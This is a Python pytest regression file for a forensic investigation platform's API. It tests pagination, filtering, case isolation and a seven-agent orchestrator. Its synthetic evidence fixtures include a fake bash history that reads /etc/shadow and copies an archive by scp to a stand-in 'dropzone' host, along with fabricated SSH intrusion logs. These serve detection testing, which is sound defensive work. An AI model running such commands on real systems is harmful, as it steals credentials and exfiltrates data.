"""
Phase 8.1 API & Orchestrator Regression Tests.

NOTE: The pagination, relationship, and orchestrator tests below use isolated,
disposable SQLite databases and clearly labelled SYNTHETIC fixtures with unique
case IDs. They validate API contracts, pagination, filtering, authorization,
and deterministic orchestration behavior — they are NOT real Case 003 Ubuntu
benchmark accuracy tests.
"""
import hashlib
import uuid
from datetime import datetime, timedelta
from pathlib import Path

import pytest
import pytest_asyncio
from httpx import ASGITransport, AsyncClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine

from app.core.database import AsyncSessionLocal, Base, get_db, init_db
from app.core.jwt import JWTService
from app.core.security import PasswordSecurity
from app.main import app
from app.models.case import Case
from app.models.entity import Entity
from app.models.evidence import Evidence
from app.models.goal import InvestigationGoal
from app.models.relationship import Relationship
from app.models.user import User, UserRole

CASE_003_ID = "f33a71b9-4ab2-4572-859f-8ac27ff7cd9a"


@pytest_asyncio.fixture
async def isolated_db_session(tmp_path: Path):
    """Provides a disposable SQLite database and overrides FastAPI get_db for the test."""
    db_file = tmp_path / f"phase8_1_synth_{uuid.uuid4().hex[:8]}.db"
    engine = create_async_engine(f"sqlite+aiosqlite:///{db_file.as_posix()}")
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    session_factory = async_sessionmaker(engine, class_=AsyncSession, expire_on_commit=False)

    async def _override_get_db():
        async with session_factory() as session:
            yield session

    previous_override = app.dependency_overrides.get(get_db)
    app.dependency_overrides[get_db] = _override_get_db
    try:
        yield session_factory, tmp_path
    finally:
        if previous_override is None:
            app.dependency_overrides.pop(get_db, None)
        else:
            app.dependency_overrides[get_db] = previous_override
        await engine.dispose()


async def _create_isolated_users(session: AsyncSession):
    inv1 = User(
        id=str(uuid.uuid4()),
        username=f"p81_inv1_{uuid.uuid4().hex[:6]}",
        email=f"p81_inv1_{uuid.uuid4().hex[:6]}@forensiq.local",
        hashed_password=PasswordSecurity.hash_password("Pass1234!"),
        role=UserRole.INVESTIGATOR,
        is_active=True,
    )
    inv2 = User(
        id=str(uuid.uuid4()),
        username=f"p81_inv2_{uuid.uuid4().hex[:6]}",
        email=f"p81_inv2_{uuid.uuid4().hex[:6]}@forensiq.local",
        hashed_password=PasswordSecurity.hash_password("Pass1234!"),
        role=UserRole.INVESTIGATOR,
        is_active=True,
    )
    session.add_all([inv1, inv2])
    await session.commit()
    return inv1, inv2


async def get_or_create_test_users():
    await init_db()
    async with AsyncSessionLocal() as session:
        stmt1 = select(User).filter(User.username == "phase8_inv1")
        inv1 = (await session.execute(stmt1)).scalars().first()
        if not inv1:
            inv1 = User(
                id=str(uuid.uuid4()),
                username="phase8_inv1",
                email="phase8_inv1@forensiq.org",
                hashed_password=PasswordSecurity.hash_password("Pass1234!"),
                role=UserRole.INVESTIGATOR,
                is_active=True,
            )
            session.add(inv1)

        stmt2 = select(User).filter(User.username == "phase8_inv2")
        inv2 = (await session.execute(stmt2)).scalars().first()
        if not inv2:
            inv2 = User(
                id=str(uuid.uuid4()),
                username="phase8_inv2",
                email="phase8_inv2@forensiq.org",
                hashed_password=PasswordSecurity.hash_password("Pass1234!"),
                role=UserRole.INVESTIGATOR,
                is_active=True,
            )
            session.add(inv2)

        await session.commit()
        await session.refresh(inv1)
        await session.refresh(inv2)
        return inv1, inv2


@pytest.mark.asyncio
async def test_case_003_activation_and_idempotence():
    """
    Task 1: Test activating CASE-2026-UBUNTU-BENCHMARK-003.
    Ensures that activation returns the existing case without creating duplicates.
    """
    inv1, _ = await get_or_create_test_users()
    token = JWTService.create_access_token(subject=inv1.id, claims={"role": inv1.role.value})
    headers = {"Authorization": f"Bearer {token}"}

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res1 = await client.post("/api/cases/activate-benchmark/case-003", headers=headers)
        assert res1.status_code == 200, f"Activation failed: {res1.text}"
        data1 = res1.json()
        assert data1["id"] == CASE_003_ID
        assert data1["case_number"] == "CASE-2026-UBUNTU-BENCHMARK-003"

        res2 = await client.post("/api/cases/activate-benchmark/case-003", headers=headers)
        assert res2.status_code == 200
        assert res2.json()["id"] == CASE_003_ID

        async with AsyncSessionLocal() as session:
            stmt = select(Case).filter(Case.case_number == "CASE-2026-UBUNTU-BENCHMARK-003")
            cases = (await session.execute(stmt)).scalars().all()
            assert len(cases) == 1, "Duplicate CASE-003 records were created!"


@pytest.mark.asyncio
async def test_paginated_entities_api(isolated_db_session):
    """
    Synthetic API regression test for GET /api/cases/{case_id}/entities.
    Validates pagination, total counts, total pages, first/middle/last pages,
    stable ordering, category filtering, search, empty results, and case isolation.
    """
    session_factory, _ = isolated_db_session
    synth_case_id = str(uuid.uuid4())
    other_case_id = str(uuid.uuid4())
    base_ts = datetime(2026, 8, 15, 10, 0, 0)

    async with session_factory() as session:
        inv1, inv2 = await _create_isolated_users(session)
        session.add_all([
            Case(
                id=synth_case_id,
                case_number=f"CASE-SYNTH-P81-ENT-{uuid.uuid4().hex[:6].upper()}",
                title="Synthetic Pagination Entities Case",
                description="Isolated synthetic fixture for entities pagination testing.",
                status="ACTIVE",
                created_by_id=inv1.id,
                assigned_investigator_id=inv1.id,
            ),
            Case(
                id=other_case_id,
                case_number=f"CASE-SYNTH-P81-OTH-{uuid.uuid4().hex[:6].upper()}",
                title="Other Private Synthetic Case",
                description="Ensures cross-case entity isolation.",
                status="ACTIVE",
                created_by_id=inv2.id,
                assigned_investigator_id=inv2.id,
            ),
        ])

        # Seed exactly 35 entities across known categories:
        # 12 EVIDENCE (including auth.log), 10 IP_ADDRESS, 8 USER_ACCOUNT, 5 FILE
        specs = []
        for i in range(12):
            name = "synthetic_auth.log" if i == 0 else f"evidence_item_{i:02d}"
            specs.append((name, "EVIDENCE"))
        for i in range(10):
            specs.append((f"198.51.100.{i + 1}", "IP_ADDRESS"))
        for i in range(8):
            specs.append((f"synth_user_{i:02d}", "USER_ACCOUNT"))
        for i in range(5):
            specs.append((f"/tmp/synth_file_{i:02d}.txt", "FILE"))

        assert len(specs) == 35
        for idx, (name, etype) in enumerate(specs):
            session.add(Entity(
                id=str(uuid.uuid4()),
                case_id=synth_case_id,
                name=name,
                entity_type=etype,
                identifier=f"SYNTH-ENT-{idx:03d}",
                properties={"synthetic": True},
                created_at=base_ts + timedelta(seconds=idx),
            ))

        # Seed 1 entity in other_case_id to verify no cross-case leakage
        session.add(Entity(
            id=str(uuid.uuid4()),
            case_id=other_case_id,
            name="other_case_secret_auth.log",
            entity_type="EVIDENCE",
            identifier="OTHER-ENT-001",
            properties={"synthetic": True},
            created_at=base_ts,
        ))
        await session.commit()

    headers_inv1 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv1.id, claims={'role': inv1.role.value})}"}
    headers_inv2 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv2.id, claims={'role': inv2.role.value})}"}

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        # 1. First, middle, and last pages with limit=10
        seen_ids = []
        for page_num, expected_len in ((1, 10), (2, 10), (3, 10), (4, 5)):
            res = await client.get(f"/api/cases/{synth_case_id}/entities?page={page_num}&limit=10", headers=headers_inv1)
            assert res.status_code == 200
            data = res.json()
            assert data["page"] == page_num
            assert data["limit"] == 10
            assert data["total"] == 35
            assert data["total_pages"] == 4
            assert len(data["items"]) == expected_len
            seen_ids.extend(item["id"] for item in data["items"])

        # Stable ordering: all 35 unique IDs returned with no duplicates
        assert len(seen_ids) == 35
        assert len(set(seen_ids)) == 35

        # 2. Repeat page 1 to verify deterministic ordering
        res_repeat = await client.get(f"/api/cases/{synth_case_id}/entities?page=1&limit=10", headers=headers_inv1)
        assert [i["id"] for i in res_repeat.json()["items"]] == seen_ids[:10]

        # 3. Category filter
        res_cat = await client.get(f"/api/cases/{synth_case_id}/entities?page=1&limit=10&category=EVIDENCE", headers=headers_inv1)
        assert res_cat.status_code == 200
        data_cat = res_cat.json()
        assert data_cat["total"] == 12
        assert data_cat["total_pages"] == 2
        assert len(data_cat["items"]) == 10
        assert all(item["entity_type"] == "EVIDENCE" for item in data_cat["items"])

        # 4. Search query (must not leak other_case_secret_auth.log)
        res_search = await client.get(f"/api/cases/{synth_case_id}/entities?page=1&limit=10&search=auth.log", headers=headers_inv1)
        assert res_search.status_code == 200
        data_search = res_search.json()
        assert data_search["total"] == 1
        assert data_search["items"][0]["name"] == "synthetic_auth.log"

        # 5. Empty search result
        res_empty = await client.get(f"/api/cases/{synth_case_id}/entities?page=1&limit=10&search=no_such_indicator_xyz", headers=headers_inv1)
        assert res_empty.status_code == 200
        assert res_empty.json()["total"] == 0
        assert res_empty.json()["items"] == []

        # 6. Case-scoped authorization
        res_forbidden = await client.get(f"/api/cases/{synth_case_id}/entities", headers=headers_inv2)
        assert res_forbidden.status_code == 403

        # 7. Invalid page/limit validation
        assert (await client.get(f"/api/cases/{synth_case_id}/entities?page=0&limit=10", headers=headers_inv1)).status_code == 400
        assert (await client.get(f"/api/cases/{synth_case_id}/entities?page=1&limit=1000", headers=headers_inv1)).status_code == 400


@pytest.mark.asyncio
async def test_paginated_relationships_api(isolated_db_session):
    """
    Synthetic API regression test for GET /api/cases/{case_id}/relationships.
    Validates pagination, total counts, total pages, first/middle/last pages,
    stable ordering, relationship_type filtering, search, empty results, and case isolation.
    """
    session_factory, _ = isolated_db_session
    synth_case_id = str(uuid.uuid4())
    base_ts = datetime(2026, 8, 15, 11, 0, 0)

    async with session_factory() as session:
        inv1, inv2 = await _create_isolated_users(session)
        session.add(Case(
            id=synth_case_id,
            case_number=f"CASE-SYNTH-P81-REL-{uuid.uuid4().hex[:6].upper()}",
            title="Synthetic Pagination Relationships Case",
            description="Isolated synthetic fixture for relationships pagination testing.",
            status="ACTIVE",
            created_by_id=inv1.id,
            assigned_investigator_id=inv1.id,
        ))

        ent_ids = []
        for i in range(12):
            eid = str(uuid.uuid4())
            ent_ids.append(eid)
            session.add(Entity(
                id=eid,
                case_id=synth_case_id,
                name=f"synth_node_{i:02d}",
                entity_type="IP_ADDRESS" if i % 2 == 0 else "EVIDENCE",
                identifier=f"SYNTH-NODE-{i:02d}",
                properties={"synthetic": True},
                created_at=base_ts + timedelta(seconds=i),
            ))

        # Seed exactly 60 relationships: 20 MENTIONED_IN, 20 CONNECTED_TO, 20 MEMBER_OF
        rel_types = ["MENTIONED_IN"] * 20 + ["CONNECTED_TO"] * 20 + ["MEMBER_OF"] * 20
        for idx, rtype in enumerate(rel_types):
            session.add(Relationship(
                id=str(uuid.uuid4()),
                case_id=synth_case_id,
                source_entity_id=ent_ids[idx % len(ent_ids)],
                target_entity_id=ent_ids[(idx + 1) % len(ent_ids)],
                relationship_type=rtype,
                confidence=0.9,
                properties={"synthetic": True},
                created_at=base_ts + timedelta(seconds=idx),
            ))
        await session.commit()

    headers_inv1 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv1.id, claims={'role': inv1.role.value})}"}
    headers_inv2 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv2.id, claims={'role': inv2.role.value})}"}

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        # 1. First, middle, and last pages with limit=25
        seen_ids = []
        for page_num, expected_len in ((1, 25), (2, 25), (3, 10)):
            res = await client.get(f"/api/cases/{synth_case_id}/relationships?page={page_num}&limit=25", headers=headers_inv1)
            assert res.status_code == 200
            data = res.json()
            assert data["page"] == page_num
            assert data["limit"] == 25
            assert data["total"] == 60
            assert data["total_pages"] == 3
            assert len(data["items"]) == expected_len
            assert "source" in data["items"][0]
            assert "target" in data["items"][0]
            seen_ids.extend(item["id"] for item in data["items"])

        assert len(seen_ids) == 60
        assert len(set(seen_ids)) == 60

        # 2. Filter by relationship_type
        res_type = await client.get(
            f"/api/cases/{synth_case_id}/relationships?page=1&limit=25&relationship_type=MENTIONED_IN",
            headers=headers_inv1,
        )
        assert res_type.status_code == 200
        data_type = res_type.json()
        assert data_type["total"] == 20
        assert len(data_type["items"]) == 20
        assert all(item["relationship_type"] == "MENTIONED_IN" for item in data_type["items"])

        # 3. Empty search result
        res_empty = await client.get(
            f"/api/cases/{synth_case_id}/relationships?page=1&limit=25&search=NO_SUCH_REL_TYPE",
            headers=headers_inv1,
        )
        assert res_empty.status_code == 200
        assert res_empty.json()["total"] == 0
        assert res_empty.json()["items"] == []

        # 4. Case-scoped authorization
        assert (await client.get(f"/api/cases/{synth_case_id}/relationships", headers=headers_inv2)).status_code == 403

        # 5. Invalid limit validation
        assert (await client.get(f"/api/cases/{synth_case_id}/relationships?page=1&limit=-5", headers=headers_inv1)).status_code == 400


@pytest.mark.asyncio
async def test_optimized_orchestrator_results_and_agent_telemetry(isolated_db_session):
    """
    Synthetic workflow regression test for POST /api/orchestrator/run/{case_id}
    followed by GET /api/orchestrator/results/{case_id}.
    Executes the real deterministic investigation workflow over local synthetic
    artifacts with valid SHA-256 hashes (not real Case 003 benchmark data).
    """
    session_factory, tmp_path = isolated_db_session
    synth_case_id = str(uuid.uuid4())
    ev_dir = tmp_path / "orch_synth_evidence"
    ev_dir.mkdir(parents=True, exist_ok=True)

    artifacts = {
        "auth.log": (
            "LOG",
            "text/plain",
            (
                b"Aug 15 22:10:04 synth-srv sshd[4102]: Failed password for invalid user admin from 198.51.100.45 port 51220 ssh2\n"
                b"Aug 15 22:11:02 synth-srv sshd[4119]: Accepted password for secops_admin from 198.51.100.45 port 51250 ssh2\n"
            ),
        ),
        "bash_history.txt": (
            "FILE",
            "text/plain",
            b"whoami\ncat /etc/shadow\nscp -P 2222 /tmp/staging.tar.gz dropzone@203.0.113.190:/incoming/\n",
        ),
        "network_conns.csv": (
            "DOCUMENT",
            "text/csv",
            (
                b"proto,local_address,local_port,remote_address,remote_port,state\n"
                b"tcp,192.0.2.10,22,198.51.100.45,51250,ESTABLISHED\n"
                b"tcp,192.0.2.10,48820,203.0.113.190,2222,ESTABLISHED\n"
            ),
        ),
    }

    ev_ids = []
    async with session_factory() as session:
        inv1, inv2 = await _create_isolated_users(session)
        session.add(Case(
            id=synth_case_id,
            case_number=f"CASE-SYNTH-P81-ORCH-{uuid.uuid4().hex[:6].upper()}",
            title="Synthetic Orchestrator Telemetry Case",
            description="Isolated synthetic case for orchestrator results and agent telemetry verification.",
            status="ACTIVE",
            created_by_id=inv1.id,
            assigned_investigator_id=inv1.id,
        ))
        session.add(InvestigationGoal(
            id=str(uuid.uuid4()),
            case_id=synth_case_id,
            goal_text="Investigate suspicious SSH login and outbound transfer activity.",
            priority="HIGH",
            status="ACTIVE",
        ))
        for fname, (ftype, mime, content) in artifacts.items():
            eid = str(uuid.uuid4())
            ev_ids.append(eid)
            fpath = ev_dir / f"{eid}_{fname}"
            fpath.write_bytes(content)
            session.add(Evidence(
                id=eid,
                case_id=synth_case_id,
                file_name=fname,
                file_path=str(fpath),
                file_type=ftype,
                mime_type=mime,
                hash_sha256=hashlib.sha256(content).hexdigest(),
                file_size_bytes=str(len(content)),
                extracted_metadata={"synthetic": True},
            ))
        await session.commit()

    headers_inv1 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv1.id, claims={'role': inv1.role.value})}"}
    headers_inv2 = {"Authorization": f"Bearer {JWTService.create_access_token(subject=inv2.id, claims={'role': inv2.role.value})}"}

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        # Execute real deterministic workflow
        run_res = await client.post(f"/api/orchestrator/run/{synth_case_id}", headers=headers_inv1)
        assert run_res.status_code == 200, f"Orchestrator run failed: {run_res.text}"
        assert run_res.json()["status"] == "success"

        # Retrieve serialized results & agent telemetry
        res = await client.get(f"/api/orchestrator/results/{synth_case_id}", headers=headers_inv1)
        assert res.status_code == 200, f"Results fetch failed: {res.text}"
        data = res.json()
        assert data["status"] == "success"

        # Verify findings & evidence provenance
        findings = data["findings"]["raw"]
        assert len(findings) >= 1
        assert all(f.get("evidence_id") in ev_ids for f in findings if f.get("evidence_id"))

        # Verify knowledge graph sampling & counts
        kg = data["correlations"]["knowledge_graph"]
        assert kg["total_entities_in_case"] >= 2
        assert kg["total_relationships_in_case"] >= 1
        assert len(kg["nodes"]) <= 250
        assert len(kg["edges"]) <= 500
        assert isinstance(kg["is_sampled"], bool)

        # Verify agent telemetry contains all 7 expected agents
        telemetry = data["agent_telemetry"]
        assert len(telemetry) == 7
        agent_names = {a["agent_name"] for a in telemetry}
        assert agent_names == {
            "PlannerAgent",
            "EvidenceAnalysisAgent",
            "EntityExtractionAgent",
            "TimelineReconstructionAgent",
            "CorrelationAgent",
            "AnomalyDetectionAgent",
            "LeadGenerationAgent",
        }
        assert all(a["status"] in {"COMPLETED", "SKIPPED"} for a in telemetry)

        # Execution logs populated
        assert len(data["execution_logs"]) > 0

        # Case isolation: unauthorized investigator blocked
        res_unauth = await client.get(f"/api/orchestrator/results/{synth_case_id}", headers=headers_inv2)
        assert res_unauth.status_code == 403


@pytest.mark.asyncio
async def test_cross_case_isolation_and_unauthorized_access():
    """
    Task 6: Test case-level authorization and isolation.
    """
    inv1, inv2 = await get_or_create_test_users()

    async with AsyncSessionLocal() as session:
        priv_case = Case(
            id=str(uuid.uuid4()),
            case_number=f"CASE-PRIV-{uuid.uuid4().hex[:6]}",
            title="Private Case",
            description="Confidential to Inv2",
            status="ACTIVE",
            created_by_id=inv2.id,
            assigned_investigator_id=inv2.id,
        )
        session.add(priv_case)
        await session.commit()
        priv_id = priv_case.id

    token_inv1 = JWTService.create_access_token(subject=inv1.id, claims={"role": inv1.role.value})
    headers_inv1 = {"Authorization": f"Bearer {token_inv1}"}

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        assert (await client.get(f"/api/cases/{priv_id}/entities", headers=headers_inv1)).status_code == 403
        assert (await client.get(f"/api/cases/{priv_id}/relationships", headers=headers_inv1)).status_code == 403
        assert (await client.get(f"/api/cases/{uuid.uuid4()}/entities", headers=headers_inv1)).status_code == 404
